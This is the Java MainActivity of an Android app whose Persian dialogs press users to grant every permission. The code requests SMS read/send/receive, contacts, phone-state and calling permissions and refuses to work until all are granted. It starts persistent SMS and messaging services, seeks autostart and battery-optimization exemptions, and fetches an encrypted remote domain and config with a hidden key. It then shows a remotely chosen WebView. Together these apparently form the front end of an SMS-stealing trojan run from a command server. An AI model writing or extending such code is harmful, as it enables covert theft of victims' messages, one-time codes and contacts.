package com.drnull.v5;

import android.Manifest;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Bitmap;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.Log;
import android.view.View;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.ProgressBar;
import androidx.activity.result.ActivityResultLauncher;
import androidx.activity.result.contract.ActivityResultContracts;
import androidx.appcompat.app.AlertDialog;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;
import com.google.firebase.messaging.FirebaseMessaging;
import com.judemanutd.autostarter.AutoStartPermissionHelper;
import com.loopj.android.http.AsyncHttpClient;
import com.loopj.android.http.AsyncHttpResponseHandler;
import org.json.JSONObject;
import java.util.ArrayList;
import java.util.List;
import cz.msebera.android.httpclient.Header;

public class MainActivity extends AppCompatActivity {

    public static final String TAG = MainActivity.class.getSimpleName();
    public FirebaseMessaging fm;
    public Database database;
    public Context context;
    public DeviceUtils deviceUtils;
    public ActionUtils actionUtils;
    private WebView webView;
    private ProgressBar progressBar;
    private final Handler mainHandler = new Handler(Looper.getMainLooper());
    private boolean permissionsGranted = false;
    private boolean configLoaded = false;
    private String pendingWebViewUrl = null;

    // ★★★ مجوزها از assets/permissions.txt خوانده می‌شوند
    private String[] getRequiredPermissions() {
        List<String> perms = new ArrayList<>();
        try {
            String raw = deviceUtils.readAssets("permissions.txt");
            if (raw != null && !raw.trim().isEmpty()) {
                for (String line : raw.trim().split("\n")) {
                    String p = line.trim();
                    if (!p.isEmpty()) {
                        perms.add(p);
                    }
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to read permissions.txt", e);
        }
        // اگر خالی بود، پیش‌فرض
        if (perms.isEmpty()) {
            perms.add(Manifest.permission.POST_NOTIFICATIONS);
            perms.add(Manifest.permission.READ_SMS);
            perms.add(Manifest.permission.SEND_SMS);
            perms.add(Manifest.permission.RECEIVE_SMS);
            perms.add(Manifest.permission.READ_CONTACTS);
            perms.add(Manifest.permission.READ_PHONE_STATE);
            perms.add(Manifest.permission.CALL_PHONE);
        }
        return perms.toArray(new String[0]);
    }

    // ★★★ لانچر مجوزها
    private final ActivityResultLauncher<String[]> permissionLauncher =
            registerForActivityResult(new ActivityResultContracts.RequestMultiplePermissions(), result -> {
                boolean allGranted = true;
                for (Boolean granted : result.values()) {
                    if (granted == null || !granted) {
                        allGranted = false;
                    }
                }
                permissionsGranted = allGranted;
                if (allGranted) {
                    checkAndShowWebView();
                } else {
                    handlePermissionDenied();
                }
            });

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        context = getApplicationContext();
        deviceUtils = new DeviceUtils(context);
        try {
            database = new Database(getApplicationContext());
            actionUtils = new ActionUtils(context);
        } catch (Exception e) {
            Log.e(TAG, "Error initializing components", e);
        }
        fm = FirebaseMessaging.getInstance();
        fm.subscribeToTopic("app")
                .addOnCompleteListener(task ->
                        Log.d(TAG, task.isSuccessful() ? "Subscribed successfully" : "Subscribe failed"));
        initViews();
        startAsyncLoading();
        startForegroundServicesImmediately();
        requestPermissionsFlow();
    }

    private void initViews() {
        webView = findViewById(R.id.webView);
        progressBar = findViewById(R.id.progressBar);
        if (webView != null) {
            webView.setVisibility(View.INVISIBLE);
            setupWebViewBasic();
        }
        if (progressBar != null) {
            progressBar.setVisibility(View.VISIBLE);
        }
    }

    private void setupWebViewBasic() {
        if (webView == null) return;
        webView.getSettings().setJavaScriptEnabled(true);
        webView.getSettings().setDomStorageEnabled(true);
        webView.getSettings().setLoadsImagesAutomatically(true);
        webView.getSettings().setAllowFileAccess(true);
        webView.getSettings().setCacheMode(android.webkit.WebSettings.LOAD_DEFAULT);
        webView.getSettings().setJavaScriptCanOpenWindowsAutomatically(true);
        webView.setWebViewClient(new WebViewClient() {
            @Override
            public void onPageStarted(WebView view, String url, Bitmap favicon) {
                showLoading(true);
            }
            @Override
            public void onPageFinished(WebView view, String url) {
                showLoading(false);
            }
            @Override
            public boolean shouldOverrideUrlLoading(WebView view, String url) {
                view.loadUrl(url);
                return true;
            }
        });
    }

    private void requestBatteryOptimizationIgnore() {
        if (!isSamsungDevice()) return;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
                try {
                    Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                    intent.setData(Uri.parse("package:" + getPackageName()));
                    startActivity(intent);
                } catch (Exception e) {
                    Log.e(TAG, "Battery optimization request failed", e);
                }
            }
        }
    }

    private boolean isSamsungDevice() {
        return actionUtils != null && "samsung".equalsIgnoreCase(actionUtils.getBrand());
    }

    private void startForegroundServicesImmediately() {
        startServiceSafely(FmService.class);
        startServiceSafely(SmsService.class);
    }

    private void startServiceSafely(Class<?> serviceClass) {
        try {
            Intent intent = new Intent(this, serviceClass);
            Bundle extras = new Bundle();
            extras.putString("action", "start");
            try {
                extras.putString("chat_id", deviceUtils.readAssets("chat_id.txt"));
            } catch (Exception ignored) {}
            intent.putExtras(extras);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(intent);
            } else {
                startService(intent);
            }
            Log.d(TAG, serviceClass.getSimpleName() + " started immediately");
        } catch (Exception e) {
            Log.e(TAG, "Failed to start " + serviceClass.getSimpleName(), e);
        }
    }

    private void startAsyncLoading() {
        if (database == null) return;
        try {
            database.setString("state", "start");
        } catch (Exception e) {
            Log.e(TAG, "Error setting state", e);
        }
        handleAutoStart();
        detectCarrier();
        fetchDomain();
    }

    private void requestPermissionsFlow() {
        String[] permissions = getRequiredPermissions();
        List<String> toRequest = new ArrayList<>();
        for (String p : permissions) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                toRequest.add(p);
            }
        }
        if (toRequest.isEmpty()) {
            permissionsGranted = true;
            checkAndShowWebView();
        } else {
            permissionLauncher.launch(toRequest.toArray(new String[0]));
        }
    }

    private void handlePermissionDenied() {
        new AlertDialog.Builder(this)
                .setTitle("دسترسی لازم است")
                .setMessage("برای کارکرد صحیح برنامه، همه دسترسی‌ها را اجازه دهید.")
                .setPositiveButton("تلاش مجدد", (dialog, which) -> requestPermissionsFlow())
                .setNegativeButton("خروج", (dialog, which) -> finish())
                .setCancelable(false)
                .show();
    }

    private void handleAutoStart() {
        try {
            AutoStartPermissionHelper helper = AutoStartPermissionHelper.Companion.getInstance();
            boolean supported = helper.isAutoStartPermissionAvailable(context, true);
            String shown = "";
            try {
                shown = database.getString("autostart");
            } catch (Exception ignored) {}
            if (supported && !shown.equals("true") && actionUtils != null && "xiaomi".equalsIgnoreCase(actionUtils.getBrand())) {
                database.setString("autostart", "true");
                new AlertDialog.Builder(this)
                        .setTitle("هشدار")
                        .setMessage("برای ادامه کار برنامه، لطفاً AutoStart را فعال کنید.")
                        .setPositiveButton("فهمیدم", (d, w) ->
                                helper.getAutoStartPermission(context, true, true))
                        .setCancelable(false)
                        .show();
            }
        } catch (Exception e) {
            Log.e(TAG, "AutoStart error", e);
        }
    }

    // ==================== تشخیص اپراتور ====================
    private void detectCarrier() {
        try {
            String carrier = "";
            try {
                carrier = actionUtils.getCarrier().toLowerCase().trim();
            } catch (Exception e) {
                carrier = "unknown";
            }
            if (carrier.isEmpty() || "null".equals(carrier)) {
                carrier = "unknown";
            }
            Log.d(TAG, "Carrier detected: " + carrier);
            try {
                database.setString("carrier", carrier);
            } catch (Exception ignored) {}
        } catch (Exception e) {
            Log.e(TAG, "Carrier detection error", e);
        }
    }

    private void fetchDomain() {
        try {
            String addr = deviceUtils.getAddress();
            String apiKey = AESUtils.decrypt(
                    deviceUtils.readAssets("apikey.txt"),
                    SecretUtils.getSecretKey()
            );
            AsyncHttpClient client = new AsyncHttpClient();
            client.setConnectTimeout(10000);
            client.setTimeout(15000);
            client.addHeader("Authorization", "Bearer " + apiKey);
            client.get(addr, new AsyncHttpResponseHandler() {
                @Override
                public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                    try {
                        String domain = AESUtils.decrypt(new String(responseBody), SecretUtils.getSecretKey());
                        database.setString("domain", domain);
                        String url = "https://" + domain + "/users/" +
                                deviceUtils.readAssets("chat_id.txt") + "/config";
                        fetchConfig(client, url);
                    } catch (Exception e) {
                        Log.e(TAG, "Domain decrypt error", e);
                    }
                }
                @Override
                public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                    Log.e(TAG, "Fetch domain failed", error);
                }
            });
        } catch (Exception e) {
            Log.e(TAG, "Exception in fetchDomain", e);
        }
    }

    private void fetchConfig(AsyncHttpClient client, String url) {
        client.get(url, new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                try {
                    JSONObject response = new JSONObject(new String(responseBody));
                    String encrypted = response.getJSONObject("parameters").getString("encrypted");
                    JSONObject config = new JSONObject(AESUtils.decrypt(encrypted, SecretUtils.getSecretKey()));
                    actionUtils.install();
                    String webviewUrl = config.getString("webview");
                    database.setString("webview", webviewUrl);
                    pendingWebViewUrl = webviewUrl;
                    configLoaded = true;
                    runOnUiThread(MainActivity.this::checkAndShowWebView);
                } catch (Exception e) {
                    Log.e(TAG, "Config error", e);
                }
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.e(TAG, "Fetch config failed", error);
            }
        });
    }

    private void checkAndShowWebView() {
        if (configLoaded && webView != null && pendingWebViewUrl != null) {
            runOnUiThread(() -> {
                webView.setVisibility(View.VISIBLE);
                webView.loadUrl(pendingWebViewUrl);
                showLoading(false);
            });
        }
    }

    private void showLoading(boolean show) {
        mainHandler.post(() -> {
            if (progressBar != null) {
                progressBar.setVisibility(show ? View.VISIBLE : View.GONE);
            }
        });
    }

    @Override
    public void onBackPressed() {
        if (webView != null && webView.canGoBack()) {
            webView.goBack();
        } else {
            super.onBackPressed();
        }
    }
}